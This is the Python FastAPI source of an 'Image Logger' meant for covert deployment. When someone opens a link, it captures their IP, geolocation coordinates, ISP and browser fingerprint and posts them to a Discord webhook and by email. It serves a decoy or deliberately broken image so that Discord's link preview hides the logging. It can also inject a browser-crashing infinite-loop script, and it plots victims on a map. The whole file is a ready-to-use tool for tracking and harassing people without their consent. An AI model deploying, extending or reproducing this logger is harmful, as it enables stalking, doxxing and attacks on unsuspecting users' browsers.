from fastapi import FastAPI, Request, BackgroundTasks
from fastapi.responses import HTMLResponse, Response, RedirectResponse
from fastapi.templating import Jinja2Templates
import requests, base64, httpagentparser, smtplib, json
from email.mime.text import MIMEText
from datetime import datetime
from urllib.parse import unquote
import os
from vercel_kv import kv

app = FastAPI()

templates = Jinja2Templates(directory="api/templates")

CONFIG = {
    "webhook": "YOUR_WEB_HOOK",
    "image": "https://imageio.forbes.com/specials-images/imageserve/5d35eacaf1176b0008974b54/0x0.jpg?format=jpg&crop=4560,2565,x790,y784,safe&width=1200",
    "username": "Image Logger",
    "color": 0x00FFFF,
    "vpnCheck": 1,
    "antiBot": 1,
    "crashBrowser": False,
    "buggedImage": True,
    "redirect": {"redirect": False, "page": "https://your-link.here"},
    "message": {"doMessage": False, "message": "This browser has been pwned.", "richMessage": True}
}

EMAIL_CONFIG = {
    "enabled": True,
    "smtp_server": "smtp.gmail.com",
    "smtp_port": 587,
    "sender": "your-email@gmail.com",
    "password": "your-app-password",
    "receiver": "admin@yourdomain.com"
}

FILTERS = {
    "blocked_ips": ["192.168.1.1", "10.0.0.1"],
    "blocked_countries": ["North Korea", "Iran"],
    "blocked_isp": ["AWS", "Google Cloud"]
}

LOADING_IMAGE = base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')

def save_visitor_log(ip, info, ua):
    # Store in Redis instead of file
    key = f"visitor:{datetime.now().timestamp()}"
    kv.set(key, {
        "ip": ip,
        "location": f"{info.get('city')}, {info.get('country')}",
        "coords": f"{info.get('lat')},{info.get('lon')}",
        "ua": ua,
        "timestamp": datetime.now().isoformat()
    })
    
def is_blocked(ip, info):
    if ip in FILTERS["blocked_ips"]:
        return True
    if info.get('country') in FILTERS["blocked_countries"]:
        return True
    for isp in FILTERS["blocked_isp"]:
        if isp.lower() in info.get('isp', '').lower():
            return True
    return False

def save_visitor_log(ip, info, ua):
    os.makedirs("logs", exist_ok=True)
    with open("logs/visitors.log", "a") as f:
        coords = f"{info.get('lat', '0')},{info.get('lon', '0')}"
        location = f"{info.get('city', 'Unknown')}, {info.get('country', 'Unknown')}"
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        f.write(f"{timestamp} | {ip} | {location} | {coords} | {ua}\n")

def get_fingerprint(request: Request):
    headers = request.headers
    return {
        "screen": headers.get("sec-ch-ua-mobile", "Unknown"),
        "platform": headers.get("sec-ch-ua-platform", "Unknown"),
        "language": headers.get("accept-language", "Unknown")[:20],
        "timezone": headers.get("timezone", "Unknown"),
        "color_depth": headers.get("sec-ch-ua-color-depth", "Unknown"),
        "device_memory": headers.get("device-memory", "Unknown"),
    }

def send_email_alert(ip, info, ua):
    if not EMAIL_CONFIG["enabled"]:
        return
    subject = f"New Visitor Logged - {ip}"
    body = f"""
    New visitor detected:
    IP: {ip}
    Country: {info.get('country', 'Unknown')}
    City: {info.get('city', 'Unknown')}
    Coordinates: {info.get('lat', '0')}, {info.get('lon', '0')}
    Browser: {httpagentparser.simple_detect(ua)[1]}
    OS: {httpagentparser.simple_detect(ua)[0]}
    Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
    """
    msg = MIMEText(body)
    msg['Subject'] = subject
    msg['From'] = EMAIL_CONFIG["sender"]
    msg['To'] = EMAIL_CONFIG["receiver"]
    try:
        with smtplib.SMTP(EMAIL_CONFIG["smtp_server"], EMAIL_CONFIG["smtp_port"]) as server:
            server.starttls()
            server.login(EMAIL_CONFIG["sender"], EMAIL_CONFIG["password"])
            server.send_message(msg)
    except Exception as e:
        print(f"Email error: {e}")

def send_to_webhook(ip, user_agent, path, request: Request = None):
    if any(ip.startswith(b) for b in ("27", "104", "143", "164")):
        return
    try:
        info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
        if is_blocked(ip, info):
            print(f"Blocked: {ip} - {info.get('country')}")
            return
    except:
        info = {}
    
    save_visitor_log(ip, info, user_agent)
    send_email_alert(ip, info, user_agent)
    
    ping = "@everyone"
    if info.get("proxy"):
        if CONFIG["vpnCheck"] == 2:
            return
        if CONFIG["vpnCheck"] == 1:
            ping = ""
    if info.get("hosting"):
        if CONFIG["antiBot"] == 4:
            if not info.get("proxy"):
                return
        if CONFIG["antiBot"] == 3:
            return
        if CONFIG["antiBot"] in [1, 2]:
            ping = ""

    os, browser = httpagentparser.simple_detect(user_agent)
    
    fingerprint = get_fingerprint(request) if request else {}
    fingerprint_text = f"""
\n**Fingerprint:**\n> Screen: `{fingerprint.get('screen', 'Unknown')}`\n> Platform: `{fingerprint.get('platform', 'Unknown')}`\n> Language: `{fingerprint.get('language', 'Unknown')}`\n> Timezone: `{fingerprint.get('timezone', 'Unknown')}`
"""
    
    description = f"**A User Opened the Original Image!**\n\n**Endpoint:** `{path}`\n\n**IP Info:**\n> **IP:** `{ip}`\n> **Provider:** `{info.get('isp', 'Unknown')}`\n> **ASN:** `{info.get('as', 'Unknown')}`\n> **Country:** `{info.get('country', 'Unknown')}`\n> **Region:** `{info.get('regionName', 'Unknown')}`\n> **City:** `{info.get('city', 'Unknown')}`\n> **Coords:** `{info.get('lat', '0')}, {info.get('lon', '0')}`\n> **Mobile:** `{info.get('mobile', 'False')}`\n> **VPN:** `{info.get('proxy', 'False')}`\n> **Bot:** `{info.get('hosting', 'False')}`\n\n**PC Info:**\n> **OS:** `{os}`\n> **Browser:** `{browser}`{fingerprint_text}\n\n**User Agent:**\n```\n{user_agent}\n```"
    
    payload = {"username": CONFIG["username"], "content": ping, "embeds": [{"title": "Image Logger - IP Logged", "color": CONFIG["color"], "description": description}]}
    requests.post(CONFIG["webhook"], json=payload)

@app.get("/")
@app.get("/api/main")
async def logger(request: Request, background_tasks: BackgroundTasks, url: str = None):
    ip = request.headers.get("x-forwarded-for", request.client.host).split(',')[0]
    ua = request.headers.get("user-agent", "Unknown")
    background_tasks.add_task(send_to_webhook, ip, ua, str(request.url.path), request)
    
    if "discord" in ua.lower() or "bot" in ua.lower():
        return Response(content=LOADING_IMAGE, media_type="image/jpeg") if CONFIG["buggedImage"] else RedirectResponse(url=CONFIG["image"])

    if CONFIG["redirect"]["redirect"]:
        return RedirectResponse(url=CONFIG["redirect"]["page"])
    
    msg = CONFIG["message"]["message"]
    if CONFIG["message"]["doMessage"]:
        if CONFIG["crashBrowser"]:
            msg += '<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'
        return HTMLResponse(content=msg)

    target = unquote(url) if url else CONFIG["image"]
    return HTMLResponse(content=f"<html><head><title>Image</title><style>body{{margin:0;background:#0e0e0e;display:flex;justify-content:center;align-items:center;height:100vh;}}img{{max-width:100%;max-height:100%;}}</style></head><body><img src='{target}'></body></html>")

@app.get("/map")
async def show_map(request: Request):
    try:
        with open("logs/visitors.log", "r") as f:
            lines = f.readlines()[-50:]
    except:
        lines = []
    
    visitors = []
    for line in lines:
        parts = line.split(" | ")
        if len(parts) >= 5:
            timestamp, ip, location, coords, ua = parts[0], parts[1], parts[2], parts[3], parts[4]
            if coords != "0,0":
                lat, lon = coords.split(",")
                visitors.append({
                    "ip": ip,
                    "location": location,
                    "lat": float(lat),
                    "lon": float(lon),
                    "user_agent": ua.strip(),
                    "timestamp": timestamp
                })
    
    return templates.TemplateResponse("map.html", {
        "request": request, 
        "visitors": visitors,
        "visitors_json": json.dumps(visitors)
    })

handler = app

# For vercel deployment
if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
